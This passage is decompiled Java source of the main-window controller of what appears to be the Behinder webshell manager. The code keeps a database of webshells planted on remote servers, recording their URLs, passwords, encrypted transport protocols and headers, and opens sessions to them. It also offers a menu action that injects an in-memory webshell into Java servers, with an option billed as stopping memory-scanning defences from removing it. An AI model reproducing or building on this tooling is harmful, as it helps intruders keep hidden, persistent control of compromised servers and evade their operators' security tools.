        ComboBox<String> shellCatagory = new ComboBox<String>();
        try {
            JSONArray catagoryArr = this.shellManager.listCatagory();
            ObservableList<String> catagoryList = FXCollections.observableArrayList();
            for (int i = 0; i < catagoryArr.length(); ++i) {
                JSONObject catagoryObj = catagoryArr.getJSONObject(i);
                catagoryList.add(catagoryObj.getString("name"));
            }
            shellCatagory.setItems(catagoryList);
            shellCatagory.getSelectionModel().select(0);
        } catch (Exception e2) {
            e2.printStackTrace();
        }
        TextArea header = new TextArea();
        header.setPromptText("\u8bf7\u8f93\u5165\u81ea\u5b9a\u4e49\u8bf7\u6c42\u5934Key:value\u5bf9\uff0c\u4e00\u884c\u4e00\u4e2a\uff0c\u5982\uff1aUser-Agent: Just_For_Fun");
        header.setPrefHeight(100.0);
        TextArea comment = new TextArea();
        comment.setPromptText("\u8bf7\u8f93\u5165\u5907\u6ce8\u4fe1\u606f");
        comment.setPrefHeight(50.0);
        GridPane vpsInfoPane = new GridPane();
        GridPane.setMargin(vpsInfoPane, new Insets(20.0, 0.0, 0.0, 0.0));
        vpsInfoPane.setVgap(10.0);
        vpsInfoPane.setMaxWidth(Double.MAX_VALUE);
        vpsInfoPane.add(new Label("URL\uff1a"), 0, 0);
        vpsInfoPane.add(urlText, 1, 0);
        vpsInfoPane.add(new Label("\u811a\u672c\u7c7b\u578b\uff1a"), 0, 1);
        vpsInfoPane.add(shellTypeCombo, 1, 1);
        vpsInfoPane.add(new Label("\u52a0\u5bc6\u7c7b\u578b\uff1a"), 0, 2);
        vpsInfoPane.add(transTypeHbox, 1, 2);
        final Label passLabel = new Label("\u8fde\u63a5\u5bc6\u7801\uff1a");
        vpsInfoPane.add(passLabel, 0, 3);
        final Label extraPassLabel = new Label("\u8fde\u63a5\u5bc6\u7801\uff1a");
        vpsInfoPane.add(new Label("\u5206\u7c7b\uff1a"), 0, 4);
        vpsInfoPane.add(shellCatagory, 1, 4);
        vpsInfoPane.add(new Label("\u81ea\u5b9a\u4e49\u8bf7\u6c42\u5934\uff1a"), 0, 5);
        vpsInfoPane.add(header, 1, 5);
        vpsInfoPane.add(new Label("\u5907\u6ce8\uff1a"), 0, 6);
        vpsInfoPane.add(comment, 1, 6);
        transTypeGroup.selectedToggleProperty().addListener((obs, ov, newValue) -> {
            if (newValue.getUserData().equals("legacy")) {
                typeTipLabel.setText("* \u9ed8\u8ba4\uff1a\u4f7f\u7528\u51b0\u874ev3.0\u5185\u7f6e\u52a0\u5bc6\u6a21\u5f0f");
                passLabel.setText("\u8fde\u63a5\u5bc6\u7801\uff1a");
                vpsInfoPane.getChildren().remove(this.transProtocolCombo);
                vpsInfoPane.getChildren().remove(extraPassLabel);
                vpsInfoPane.getChildren().remove(passText);
                vpsInfoPane.add(passText, 1, 3);
            } else if (newValue.getUserData().equals("customized")) {
                typeTipLabel.setText("* \u81ea\u5b9a\u4e49\uff1a\u4f7f\u7528\u81ea\u5b9a\u4e49\u4f20\u8f93\u534f\u8bae\u8fdb\u884c\u52a0\u89e3\u5bc6");
                passLabel.setText("\u4f20\u8f93\u534f\u8bae\uff1a");
                vpsInfoPane.getChildren().remove(this.transProtocolCombo);
                vpsInfoPane.add(this.transProtocolCombo, 1, 3);
                vpsInfoPane.getChildren().remove(extraPassLabel);
                vpsInfoPane.add(extraPassLabel, 0, 7);
                vpsInfoPane.getChildren().remove(passText);
                vpsInfoPane.add(passText, 1, 7);
            }
        });
        if (shellID != -1) {
            JSONObject shellObj = this.shellManager.findShell(shellID);
            String shellType = shellObj.getString("type");
            if (shellObj.getInt("transProtocolId") < 0) {
                transTypeGroup.selectToggle(legacyRadio);
                passText.setText(shellObj.getString("password"));
            } else {
                try {
                    List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolByType(shellType);
                    this.transProtocolCombo.getItems().clear();
                    for (TransProtocol transProtocol : transProtocolList) {
                        this.transProtocolCombo.getItems().add(transProtocol.getName());
                    }
                } catch (Exception e3) {
                    e3.printStackTrace();
                }
                transTypeGroup.selectToggle(customizedRadio);
                TransProtocol transProtocol = this.transProtocolDao.findTransProtocolById(shellObj.getInt("transProtocolId"));
                this.transProtocolCombo.getSelectionModel().select(transProtocol.getName());
                this.transProtocolCombo.setUserData(transProtocol.getId());
            }
            urlText.setText(shellObj.getString("url"));
            shellTypeCombo.setValue(shellType);
            shellCatagory.setValue(shellObj.getString("catagory"));
            header.setText(shellObj.getString("headers"));
            comment.setText(shellObj.getString("comment"));
        } else {
            transTypeGroup.selectToggle(legacyRadio);
        }
        shellTypeCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
            try {
                List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolByType(newValue.toString());
                this.transProtocolCombo.getItems().clear();
                for (TransProtocol transProtocol : transProtocolList) {
                    this.transProtocolCombo.getItems().add(transProtocol.getName());
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.transProtocolCombo.getSelectionModel().selectedItemProperty().addListener((opt, oldValue, newValue) -> {
            if (newValue == null) {
                return;
            }
            try {
                TransProtocol transProtocol = this.transProtocolDao.findTransProtocolByNameAndType(newValue.toString(), shellTypeCombo.getValue().toString());
                this.transProtocolCombo.setUserData(transProtocol.getId());
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        shellTypeCombo.setOnAction(event -> {});
        urlText.textProperty().addListener((observable2, oldValue, newValue) -> {
            URL url;
            try {
                url = new URL(urlText.getText().trim());
            } catch (Exception e) {
                return;
            }
            String extension = url.getPath().substring(url.getPath().lastIndexOf(".") + 1).toLowerCase();
            for (int i = 0; i < shellTypeCombo.getItems().size(); ++i) {
                if (!extension.toLowerCase().equals(shellTypeCombo.getItems().get(i))) continue;
                shellTypeCombo.getSelectionModel().select(i);
            }
        });
        Button saveBtn = new Button("\u4fdd\u5b58");
        saveBtn.setDefaultButton(true);
        Button cancelBtn = new Button("\u53d6\u6d88");
        HBox buttonBox = new HBox();
        buttonBox.setSpacing(20.0);
        buttonBox.getChildren().addAll((Node[])new Node[]{cancelBtn, saveBtn});
        buttonBox.setAlignment(Pos.BOTTOM_CENTER);
        vpsInfoPane.add(buttonBox, 0, 8);
        GridPane.setColumnSpan(buttonBox, 2);
        alert.getDialogPane().setContent(vpsInfoPane);
        if (shellID != -1) {
            JSONObject shellObj = this.shellManager.findShell(shellID);
            passText.setText(shellObj.getString("password"));
            if (shellObj.getInt("transProtocolId") >= 0) {
                TransProtocol transProtocol;
                transProtocol = this.transProtocolDao.findTransProtocolById(shellObj.getInt("transProtocolId"));
                this.transProtocolCombo.getSelectionModel().select(transProtocol.getName());
            }
            urlText.setText(shellObj.getString("url"));
            shellTypeCombo.setValue(shellObj.getString("type"));
            shellCatagory.setValue(shellObj.getString("catagory"));
            header.setText(shellObj.getString("headers"));
            comment.setText(shellObj.getString("comment"));
        }
        saveBtn.setOnAction(e -> {
            String url = urlText.getText().trim();
            if (!this.checkUrl(url)) {
                return;
            }
            String password = passText.getText();
            int transProtocolId = -1;
            if (!transTypeGroup.getSelectedToggle().getUserData().equals("legacy")) {
                if (!this.checkTransProtocolId(this.transProtocolCombo)) {
                    return;
                }
                transProtocolId = (Integer)this.transProtocolCombo.getUserData();
            }
            if (!this.checkPassword(password)) {
                return;
            }
            String type = shellTypeCombo.getValue().toString();
            String catagory = shellCatagory.getValue().toString();
            String commentStr = comment.getText();
            String headers = header.getText();
            String os = "";
            int status = Constants.SHELL_STATUS_ALIVE;
            int memType = Constants.MEMSHELL_TYPE_FILE;
            try {
                if (shellID == -1) {
                    this.shellManager.addShell(url, transProtocolId, type, password, catagory, os, commentStr, headers, status, memType);
                } else {
                    this.shellManager.updateShell(shellID, url, transProtocolId, type, password, catagory, commentStr, headers);
                }
                this.loadShellList();
            } catch (Exception e1) {
                this.showErrorMessage("\u4fdd\u5b58\u5931\u8d25", e1.getMessage());
                return;
            } finally {
                alert.getDialogPane().getScene().getWindow().hide();
            }
        });
        cancelBtn.setOnAction(e -> alert.getDialogPane().getScene().getWindow().hide());
        alert.showAndWait();
    }

    private void openShell(String url, String shellID, boolean offline) throws Exception {
        FXMLLoader loader = new FXMLLoader(this.getClass().getResource("/net/rebeyond/behinder/ui/MainWindow.fxml"));
        Parent mainWindow = (Parent)loader.load();
        MainWindowController mainWindowController = (MainWindowController)loader.getController();
        mainWindowController.init(this.shellManager.findShell(Integer.parseInt(shellID)), this.shellManager, currentProxy, offline);
        Stage stage = new Stage();
        stage.setTitle(url);
        stage.getIcons().add(new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/logo.jpg"))));
        stage.setUserData(url);
        Scene scene = new Scene(mainWindow);
        scene.getRoot().setStyle("-fx-font-family: 'Arial'");
        stage.setScene(scene);
        stage.setOnCloseRequest(e -> {
            Runnable runner = () -> {
                List<Thread> workerList = mainWindowController.getWorkList();
                for (Thread worker : workerList) {
                    while (worker.isAlive()) {
                        try {
                            worker.stop();
                        } catch (Exception exception) {
                        } catch (Error error) {}
                    }
                }
                OKHttpClientUtil.clearSession(url);
                workerList.clear();
            };
            Thread worker = new Thread(runner);
            worker.start();
        });
        stage.show();
    }

    private void loadContextMenu() {
        ContextMenu cm = new ContextMenu();
        MenuItem openBtn = new MenuItem("\u6253\u5f00");
        cm.getItems().add(openBtn);
        MenuItem openOfflineBtn = new MenuItem("\u6253\u5f00(\u79bb\u7ebf\u6a21\u5f0f)");
        cm.getItems().add(openOfflineBtn);
        MenuItem addBtn = new MenuItem("\u65b0\u589e");
        cm.getItems().add(addBtn);
        MenuItem editBtn = new MenuItem("\u7f16\u8f91");
        cm.getItems().add(editBtn);
        MenuItem delBtn = new MenuItem("\u5220\u9664");
        cm.getItems().add(delBtn);
        MenuItem copyBtn = new MenuItem("\u590d\u5236URL");
        cm.getItems().add(copyBtn);
        MenuItem memShellBtn = new MenuItem("\u6ce8\u5165\u5185\u5b58\u9a6c");
        cm.getItems().add(memShellBtn);
        SeparatorMenuItem separatorBtn = new SeparatorMenuItem();
        cm.getItems().add(separatorBtn);
        MenuItem refreshBtn = new MenuItem("\u5237\u65b0");
        cm.getItems().add(refreshBtn);
        this.shellListTable.setContextMenu(cm);
        openBtn.setOnAction(event -> {
            String url = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            String shellID = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
            try {
                this.openShell(url, shellID, false);
            } catch (Exception e) {
                e.printStackTrace();
                this.statusLabel.setText("shell\u6253\u5f00\u5931\u8d25\u3002");
            }
        });
        openOfflineBtn.setOnAction(event -> {
            String url = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            String shellID = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
            try {
                this.openShell(url, shellID, true);
            } catch (Exception e) {
                e.printStackTrace();
                this.statusLabel.setText("shell\u6253\u5f00\u5931\u8d25\u3002");
            }
        });
        addBtn.setOnAction(event -> {
            try {
                this.showShellDialog(-1);
            } catch (Exception e) {
                this.showErrorMessage("\u9519\u8bef", "\u65b0\u589e\u5931\u8d25\uff1a" + e.getMessage());
                e.printStackTrace();
            }
        });
        editBtn.setOnAction(event -> {
            String shellID = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
            try {
                this.showShellDialog(Integer.parseInt(shellID));
            } catch (Exception e) {
                this.showErrorMessage("\u9519\u8bef", "\u7f16\u8f91\u5931\u8d25\uff1a" + e.getMessage());
                e.printStackTrace();
            }
        });
        delBtn.setOnAction(event -> {
            int size = this.shellListTable.getSelectionModel().getSelectedItems().size();
            Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
            alert.setResizable(true);
            alert.setHeaderText("");
            alert.setContentText("\u8bf7\u786e\u8ba4\u662f\u5426\u5220\u9664\uff1f");
            Optional result = alert.showAndWait();
            if (result.get() == ButtonType.OK) {
                for (Object item : this.shellListTable.getSelectionModel().getSelectedItems()) {
                    String shellID = ((StringProperty)((List)item).get(this.COL_INDEX_ID)).getValue();
                    try {
                        this.shellManager.deleteShell(Integer.parseInt(shellID));
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
                try {
                    this.loadShellList();
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        });
        copyBtn.setOnAction(event -> {
            String url = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            this.copyString(url);
        });
        memShellBtn.setOnAction(event -> {
            String scriptType = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_TYPE)).getValue();
            String url = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            if (!scriptType.equals("jsp")) {
                Utils.showErrorMessage("\u63d0\u793a", "\u5185\u5b58\u9a6c\u690d\u5165\u76ee\u524d\u4ec5\u652f\u6301Java");
                return;
            }
            Alert inputDialog = new Alert(Alert.AlertType.NONE);
            inputDialog.setWidth(300.0);
            inputDialog.setResizable(true);
            inputDialog.setTitle("\u6ce8\u5165\u5185\u5b58\u9a6c");
            Window window = inputDialog.getDialogPane().getScene().getWindow();
            window.setOnCloseRequest(e -> window.hide());
            GridPane injectGridPane = new GridPane();
            injectGridPane.setVgap(15.0);
            injectGridPane.setPadding(new Insets(20.0, 20.0, 0.0, 10.0));
            Label typeLabel = new Label("\u6ce8\u5165\u7c7b\u578b\uff1a");
            ComboBox<String> typeCombo = new ComboBox<String>();
            typeCombo.setItems(FXCollections.observableArrayList("AgentNoFile", "Agent"));
            typeCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
                if (newValue.equals("Filter") || newValue.equals("Servlet")) {
                    // empty if block
                }
            });
            typeCombo.getSelectionModel().select(0);
            Label pathLabel = new Label("\u6ce8\u5165\u8def\u5f84\uff1a");
            pathLabel.setAlignment(Pos.CENTER_RIGHT);
            TextField pathText = new TextField();
            pathText.setPrefWidth(300.0);
            pathText.setPromptText(String.format("\u652f\u6301\u6b63\u5219\u8868\u8fbe\u5f0f\uff0c\u5982%smemshell.*", Utils.getContextPath(url)));
            pathText.focusedProperty().addListener((obs, oldVal, newVal) -> {
                if (pathText.getText().equals("")) {
                    pathText.setText(Utils.getContextPath(url) + "memshell");
                }
            });
            CheckBox antiAgentCheckBox = new CheckBox("\u9632\u68c0\u6d4b");
            Label antiAgentMemo = new Label("*\u9632\u68c0\u6d4b\u53ef\u907f\u514d\u76ee\u6807JVM\u8fdb\u7a0b\u88ab\u6ce8\u5165\uff0c\u53ef\u907f\u514d\u5185\u5b58\u67e5\u6740\u63d2\u4ef6\u6ce8\u5165\uff0c\u540c\u65f6\u5bb9\u5668\u91cd\u542f\u524d\u5185\u5b58\u9a6c\u4e5f\u65e0\u6cd5\u518d\u6b21\u6ce8\u5165");
            antiAgentMemo.setTextFill(Color.RED);
            Button cancelBtn = new Button("\u53d6\u6d88");
            Button saveBtn = new Button("\u4fdd\u5b58");
            saveBtn.setDefaultButton(true);
            saveBtn.setOnAction(e -> {
                String shellID = ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
                String type = typeCombo.getValue().toString();
                this.injectMemShell(Integer.parseInt(shellID), type, pathText.getText().trim(), antiAgentCheckBox.isSelected());
                inputDialog.getDialogPane().getScene().getWindow().hide();
            });
            cancelBtn.setOnAction(e -> inputDialog.getDialogPane().getScene().getWindow().hide());
            injectGridPane.add(typeLabel, 0, 0);
            injectGridPane.add(typeCombo, 1, 0);
            injectGridPane.add(pathLabel, 0, 1);
            injectGridPane.add(pathText, 1, 1);
            injectGridPane.add(antiAgentCheckBox, 0, 2);
            injectGridPane.add(antiAgentMemo, 0, 3, 2, 1);
            HBox buttonBox = new HBox();
            buttonBox.setSpacing(20.0);
            buttonBox.setAlignment(Pos.CENTER);
            buttonBox.getChildren().add(cancelBtn);
            buttonBox.getChildren().add(saveBtn);
            GridPane.setColumnSpan(buttonBox, 2);
            injectGridPane.add(buttonBox, 0, 4);
            inputDialog.getDialogPane().setContent(injectGridPane);
            inputDialog.showAndWait();
        });
        refreshBtn.setOnAction(event -> {
            try {
                this.loadShellList();
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    private int getMemTypeFromType(String type) {
        if (type.equals("Agent")) {
            return Constants.MEMSHELL_TYPE_AGENT;
        }
        if (type.equals("AgentNoFile")) {
            return Constants.MEMSHELL_TYPE_AGENT;
        }
        if (type.equals("Filter")) {
            return Constants.MEMSHELL_TYPE_FILTER;
        }
        if (type.equals("Servlet")) {
            return Constants.MEMSHELL_TYPE_SERVLET;
        }
        return Constants.MEMSHELL_TYPE_FILE;
    }

    private void addShell(JSONObject shellEntity) throws Exception {
        String url = Utils.getOrDefault(shellEntity, "url", String.class);
        String password = Utils.getOrDefault(shellEntity, "password", String.class);
        String type = Utils.getOrDefault(shellEntity, "type", String.class);
        String catagory = Utils.getOrDefault(shellEntity, "catagory", String.class);
        String os = Utils.getOrDefault(shellEntity, "os", String.class);
        String comment = Utils.getOrDefault(shellEntity, "comment", String.class);
        String headers = Utils.getOrDefault(shellEntity, "headers", String.class);
        int status = Integer.parseInt(Utils.getOrDefault(shellEntity, "status", Integer.TYPE));
        int memType = Integer.parseInt(Utils.getOrDefault(shellEntity, "memType", Integer.TYPE));
        int transProtocolId = Integer.parseInt(Utils.getOrDefault(shellEntity, "transProtocolId", Integer.TYPE));
        this.shellManager.addShell(url, transProtocolId, type, password, catagory, os, comment, headers, status, memType);
    }

    private void loadShellList() throws Exception {
        this.searchShellTxt.setText("");
        this.shellListTable.getItems().clear();
        JSONArray shellList = this.shellManager.listShell();
        this.fillShellRows(shellList);
    }

    private void fillShellRows(JSONArray jsonArray) {
        ObservableList data = FXCollections.observableArrayList();
        for (int i = 0; i < jsonArray.length(); ++i) {
            JSONObject rowObj = jsonArray.getJSONObject(i);
            try {
                int id = rowObj.getInt("id");
                String url = rowObj.getString("url");
                String ip = rowObj.getString("ip");
                String type = rowObj.getString("type");
                String os = rowObj.getString("os");
                String comment = rowObj.getString("comment");
                SimpleDateFormat df = new SimpleDateFormat("yyyy/MM/dd HH:mm:ss");
                String addTime = df.format(new Timestamp(rowObj.getLong("addtime")));
                int status = rowObj.getInt("status");
                int memType = rowObj.getInt("memType");
                ArrayList<SimpleStringProperty> row = new ArrayList<SimpleStringProperty>();
                row.add(this.COL_INDEX_URL, new SimpleStringProperty(url));
                row.add(this.COL_INDEX_IP, new SimpleStringProperty(ip));
                row.add(this.COL_INDEX_TYPE, new SimpleStringProperty(type));
                row.add(this.COL_INDEX_OS, new SimpleStringProperty(os));
                row.add(this.COL_INDEX_COMMENT, new SimpleStringProperty(comment));
                row.add(this.COL_INDEX_ADDTIME, new SimpleStringProperty(addTime));
                row.add(this.COL_INDEX_STATUS, new SimpleStringProperty(status + ""));
                row.add(this.COL_INDEX_ID, new SimpleStringProperty(id + ""));
                row.add(this.COL_INDEX_MEMTYPE, new SimpleStringProperty(memType + ""));
                data.add(row);
                continue;
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
        this.shellListTable.setItems(data);
    }

    private void copyString(String str) {
        Clipboard clipboard = Clipboard.getSystemClipboard();
        ClipboardContent content = new ClipboardContent();
        content.putString(str);
        clipboard.setContent(content);
    }

    private void showErrorMessage(String title, String msg) {
        Alert alert = new Alert(Alert.AlertType.ERROR);
        Window window = alert.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(event -> window.hide());
        alert.setTitle(title);
        alert.setHeaderText("");
        alert.setContentText(msg);
        alert.show();
    }

    private void initCatagoryMenu() {
        ContextMenu treeContextMenu = new ContextMenu();
        MenuItem addCatagoryBtn = new MenuItem("\u65b0\u589e");
        treeContextMenu.getItems().add(addCatagoryBtn);
        MenuItem delCatagoryBtn = new MenuItem("\u5220\u9664");
        treeContextMenu.getItems().add(delCatagoryBtn);
        addCatagoryBtn.setOnAction(event -> {
            Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
            alert.setTitle("\u65b0\u589e\u5206\u7c7b");
            alert.setHeaderText("");
            GridPane panel = new GridPane();
            Label cataGoryNameLable = new Label("\u8bf7\u8f93\u5165\u5206\u7c7b\u540d\u79f0\uff1a");
            TextField cataGoryNameTxt = new TextField();
            Label cataGoryCommentLable = new Label("\u8bf7\u8f93\u5165\u5206\u7c7b\u63cf\u8ff0\uff1a");
            TextField cataGoryCommentTxt = new TextField();
            panel.add(cataGoryNameLable, 0, 0);
            panel.add(cataGoryNameTxt, 1, 0);
            panel.add(cataGoryCommentLable, 0, 1);
            panel.add(cataGoryCommentTxt, 1, 1);
            panel.setVgap(20.0);
            alert.getDialogPane().setContent(panel);
            Optional result = alert.showAndWait();
            if (result.get() == ButtonType.OK) {
                try {
                    if (this.shellManager.addCatagory(cataGoryNameTxt.getText(), cataGoryCommentTxt.getText()) > 0) {
                        this.statusLabel.setText("\u5206\u7c7b\u65b0\u589e\u5b8c\u6210");
                        this.initCatagoryTree();
                    }
                } catch (Exception e) {
                    this.statusLabel.setText("\u5206\u7c7b\u65b0\u589e\u5931\u8d25\uff1a" + e.getMessage());
                    e.printStackTrace();
                }
            }
        });
        delCatagoryBtn.setOnAction(event -> {
            if (this.catagoryTreeView.getSelectionModel().getSelectedItem() == null) {
                return;
            }
            Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
            alert.setHeaderText("");
            alert.setContentText("\u8bf7\u786e\u8ba4\u662f\u5426\u5220\u9664\uff1f\u4ec5\u5220\u9664\u5206\u7c7b\u4fe1\u606f\uff0c\u4e0d\u4f1a\u5220\u9664\u8be5\u5206\u7c7b\u4e0b\u7684\u7f51\u7ad9\u3002");
            Optional result = alert.showAndWait();
            if (result.get() == ButtonType.OK) {
                try {
                    String cataGoryName = ((TreeItem)this.catagoryTreeView.getSelectionModel().getSelectedItem()).getValue().toString();
                    if (this.shellManager.deleteCatagory(cataGoryName) > 0) {
                        this.statusLabel.setText("\u5206\u7c7b\u5220\u9664\u5b8c\u6210");
                        this.initCatagoryTree();
                    }
                } catch (Exception e) {
                    this.statusLabel.setText("\u5206\u7c7b\u5220\u9664\u5931\u8d25\uff1a" + e.getMessage());
                    e.printStackTrace();
                }
            }
        });
        this.catagoryTreeView.setContextMenu(treeContextMenu);
        this.catagoryTreeView.setOnMouseClicked(event -> {
            TreeItem currentTreeItem = (TreeItem)this.catagoryTreeView.getSelectionModel().getSelectedItem();
            if (currentTreeItem.isLeaf()) {
                String catagoryName = currentTreeItem.getValue().toString();
                try {
                    this.shellListTable.getItems().clear();
                    JSONArray shellList = this.shellManager.findShellByCatagory(catagoryName);
                    this.fillShellRows(shellList);
                } catch (Exception e) {
                    e.printStackTrace();
                }
            } else {
                try {
                    this.shellListTable.getItems().clear();
                    this.loadShellList();
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        });
    }

    private void initCatagoryTree() throws Exception {
        JSONArray catagoryList = this.shellManager.listCatagory();
        TreeItem<String> rootItem = new TreeItem<String>("\u5206\u7c7b\u5217\u8868", new ImageView());
        for (int i = 0; i < catagoryList.length(); ++i) {
            JSONObject catagoryObj = catagoryList.getJSONObject(i);
            TreeItem<String> treeItem = new TreeItem<String>(catagoryObj.getString("name"));
            rootItem.getChildren().add(treeItem);
        }
        rootItem.setExpanded(true);
        this.catagoryTreeView.setRoot(rootItem);
        this.catagoryTreeView.getSelectionModel().select(rootItem);
    }

    private void importData() throws Exception {
        FileChooser fileChooser = new FileChooser();
        fileChooser.setTitle("\u8bf7\u9009\u62e9\u9700\u8981\u5bfc\u5165\u7684data.db\u6587\u4ef6");
        File selectdFile = fileChooser.showOpenDialog(this.shellListTable.getScene().getWindow());
        if (selectdFile == null) {
            return;
        }
        String dbPath = selectdFile.getAbsolutePath();
        ShellManager oldShellManager = new ShellManager(dbPath);
        JSONArray shells = oldShellManager.listShell();
        Runnable runner = () -> {
            int count = 0;
            int duplicateCount = 0;
            for (int i = 0; i < shells.length(); ++i) {
                JSONObject shellEntity = shells.getJSONObject(i);
                try {
                    int finalCount = count++;
                    Platform.runLater(() -> this.statusLabel.setText(String.format("\u6b63\u5728\u5bfc\u5165%d/%d...", finalCount, shells.length())));
                    this.addShell(shellEntity);
                    continue;
                } catch (Exception e) {
                    if (!e.getMessage().equals("\u8be5URL\u5df2\u5b58\u5728")) continue;
                    ++duplicateCount;
                }
            }
            int finalCount1 = count;
            int finalDuplicateCount = duplicateCount;
            Platform.runLater(() -> {
                this.statusLabel.setText("\u5bfc\u5165\u5b8c\u6210\u3002");
                Utils.showInfoMessage("\u63d0\u793a", String.format("\u5bfc\u5165\u5b8c\u6210\uff0c\u5171\u6709%d\u6761\u6570\u636e\uff0c%d\u6761\u6570\u636e\u5df2\u5b58\u5728\uff0c\u65b0\u5bfc\u5165%d\u6570\u636e\uff0c", shells.length(), finalDuplicateCount, finalCount1));
                try {
                    this.loadShellList();
                } catch (Exception exception) {
                    // empty catch block
                }
            });
            oldShellManager.closeConnection();
        };
        Thread worker = new Thread(runner);
        worker.start();
    }

    private String getSelectedShellID() {
        return ((StringProperty)((List)this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
    }

    private int getShellID(ArrayList<SimpleStringProperty> item) {
        return Integer.parseInt(item.get(this.COL_INDEX_ID).getValue());
    }

    private String getShellUrl(ArrayList<SimpleStringProperty> item) {
        return item.get(this.COL_INDEX_URL).getValue();
    }
}

